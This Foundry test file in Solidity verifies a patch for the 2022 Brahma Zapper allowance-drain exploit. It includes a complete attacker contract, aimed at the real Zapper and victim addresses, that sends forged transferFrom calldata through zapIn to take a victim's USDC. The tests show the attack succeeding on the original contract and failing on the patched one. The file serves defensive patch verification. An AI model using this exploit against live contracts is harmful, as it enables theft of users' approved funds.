// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Brahma (BrahTOPG) Zapper drain (Nov 2022).
//
// The fix (patch/fix.diff): zap() requires zapCall.swapTarget to be the 1inch
// AggregationRouterV4, the only swap target the Zapper's users ever used, so the
// Zapper can no longer forward caller-chosen calldata to a token contract and spend
// the standing allowances users granted it. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/src/Zapper.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-11-BrahTOPG_exp --match-path test/BrahTOPG_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWETHP is IERC20P {
    function deposit() external payable;
}

interface IRouterV2P {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IZapperP {
    struct ZapData {
        address requiredToken;
        uint256 amountIn;
        uint256 minAmountOut;
        address allowanceTarget;
        address swapTarget;
        bytes callData;
    }

    function zapIn(ZapData calldata zapCall) external payable;
    function vault() external view returns (address);
}

address constant ZAPPER = 0xD248B30A3207A766d318C7A87F5Cf334A439446D;
address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant FRAX = 0x853d955aCEf822Db058eb8505911ED77F175b99e;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant UNI_ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
address constant VICTIM = 0xA19789f57D0E0225a82EEFF0FeCb9f3776f276a3;
address constant ONEINCH_ROUTER = 0x1111111254fb6c44bAC0beD2854e76F90643097d;

/// The attack from test/BrahTOPG_exp.sol (where the test contract itself was the
/// attacker), moved into its own contract so it can run against both versions.
contract BrahTOPGAttacker {
    function run() external payable {
        IWETHP(WETH).deposit{value: 1e15}();
        IWETHP(WETH).approve(UNI_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = WETH;
        path[1] = FRAX;
        IRouterV2P(UNI_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            IERC20P(WETH).balanceOf(address(this)), 0, path, address(this), block.timestamp
        );

        uint256 balance = IERC20P(USDC).balanceOf(VICTIM);
        uint256 allowance = IERC20P(USDC).allowance(VICTIM, ZAPPER);
        uint256 amount = balance > allowance ? allowance : balance;
        bytes memory data =
            abi.encodeWithSignature("transferFrom(address,address,uint256)", VICTIM, address(this), amount);
        IZapperP(ZAPPER).zapIn(
            IZapperP.ZapData({
                requiredToken: address(this),
                amountIn: 1,
                minAmountOut: 0,
                allowanceTarget: address(this),
                swapTarget: USDC,
                callData: data
            })
        );
    }

    // stubbed ERC20 face so the Zapper treats this contract as requiredToken
    function transferFrom(address, address, uint256) external pure returns (bool) {
        return true;
    }

    function balanceOf(address) external pure returns (uint256) {
        return 1;
    }

    function approve(address, uint256) external returns (bool) {
        IERC20P(FRAX).transfer(ZAPPER, 10);
        return true;
    }
}

/// Stand-in for the 1inch router in the functionality test (the PoC's fork state does
/// not contain the real router or its pools): pulls tokenIn from the caller with the
/// allowance the Zapper gave it and pays tokenOut 1:1 after decimal scaling.
contract MockOneInchRouter {
    function swap(address tokenIn, uint256 amountIn, address tokenOut, uint256 amountOut) external {
        IERC20P(tokenIn).transferFrom(msg.sender, address(this), amountIn);
        IERC20P(tokenOut).transfer(msg.sender, amountOut);
    }
}

contract BrahTOPGPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd248b30a3207a766d318c7a87f5cf334a439446d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_933_794);
        vm.label(ZAPPER, "Zapper");
        vm.label(USDC, "USDC");
        vm.label(FRAX, "FRAX");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(ZAPPER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original Zapper the attack takes the victim's whole USDC balance.
    function test_vulnerable_drainsApproverUsdc() public {
        uint256 victimBefore = IERC20P(USDC).balanceOf(VICTIM);
        BrahTOPGAttacker attacker = new BrahTOPGAttacker();
        attacker.run{value: 1e15}();
        uint256 stolen = IERC20P(USDC).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDC", stolen, 6);
        assertEq(stolen, victimBefore, "attacker takes the victim's full balance");
        assertEq(stolen, 79_679_661_825);
        assertEq(IERC20P(USDC).balanceOf(VICTIM), 0, "victim drained");
    }

    /// The same attack against the patched Zapper reverts; the victim keeps its USDC.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = IERC20P(USDC).balanceOf(VICTIM);
        uint256 allowanceBefore = IERC20P(USDC).allowance(VICTIM, ZAPPER);
        BrahTOPGAttacker attacker = new BrahTOPGAttacker();

        vm.expectRevert(bytes("INVALID_SWAP_TARGET"));
        attacker.run{value: 1e15}();

        emit log_named_decimal_uint("patched: victim USDC", IERC20P(USDC).balanceOf(VICTIM), 6);
        emit log_named_decimal_uint("patched: attacker USDC", IERC20P(USDC).balanceOf(address(attacker)), 6);
        assertEq(IERC20P(USDC).balanceOf(VICTIM), victimBefore, "victim keeps all USDC");
        assertEq(IERC20P(USDC).balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(IERC20P(USDC).allowance(VICTIM, ZAPPER), allowanceBefore, "allowance unused");
    }

    /// An honest USDC zap through the 1inch router still works on the patched Zapper:
    /// the user's USDC is swapped to FRAX and deposited, the user receives vault shares.
    function test_patched_honestZapThroughRouterStillWorks() public {
        _applyPatch();
        vm.etch(ONEINCH_ROUTER, type(MockOneInchRouter).runtimeCode);
        deal(FRAX, ONEINCH_ROUTER, 1_000e18);

        address vault = IZapperP(ZAPPER).vault();
        uint256 amountIn = 100e6; // 100 USDC
        uint256 fraxOut = 100e18; // 100 FRAX
        uint256 sharesBefore = IERC20P(vault).balanceOf(VICTIM);
        uint256 usdcBefore = IERC20P(USDC).balanceOf(VICTIM);

        vm.prank(VICTIM); // the victim zapped this way before the hack (allowance already in place)
        IZapperP(ZAPPER).zapIn(
            IZapperP.ZapData({
                requiredToken: USDC,
                amountIn: amountIn,
                minAmountOut: fraxOut,
                allowanceTarget: ONEINCH_ROUTER,
                swapTarget: ONEINCH_ROUTER,
                callData: abi.encodeWithSelector(MockOneInchRouter.swap.selector, USDC, amountIn, FRAX, fraxOut)
            })
        );

        uint256 sharesMinted = IERC20P(vault).balanceOf(VICTIM) - sharesBefore;
        emit log_named_decimal_uint("patched: vault shares minted", sharesMinted, 18);
        assertEq(IERC20P(USDC).balanceOf(VICTIM), usdcBefore - amountIn, "exactly amountIn USDC pulled");
        assertGt(sharesMinted, 0, "user received vault shares");
        assertEq(IERC20P(FRAX).balanceOf(ZAPPER), 0, "zapper keeps no FRAX");
        assertEq(IERC20P(USDC).balanceOf(ZAPPER), 0, "zapper keeps no USDC");
    }

    /// Zaps paid directly in the want token (FRAX) skip the swap and are unaffected.
    function test_patched_wantTokenZapStillWorks() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(FRAX, user, 50e18);
        address vault = IZapperP(ZAPPER).vault();

        vm.startPrank(user);
        IERC20P(FRAX).approve(ZAPPER, 50e18);
        IZapperP(ZAPPER).zapIn(
            IZapperP.ZapData({
                requiredToken: FRAX,
                amountIn: 50e18,
                minAmountOut: 50e18,
                allowanceTarget: address(0),
                swapTarget: address(0),
                callData: ""
            })
        );
        vm.stopPrank();

        assertEq(IERC20P(FRAX).balanceOf(user), 0, "FRAX deposited");
        assertGt(IERC20P(vault).balanceOf(user), 0, "user received vault shares");
    }
}
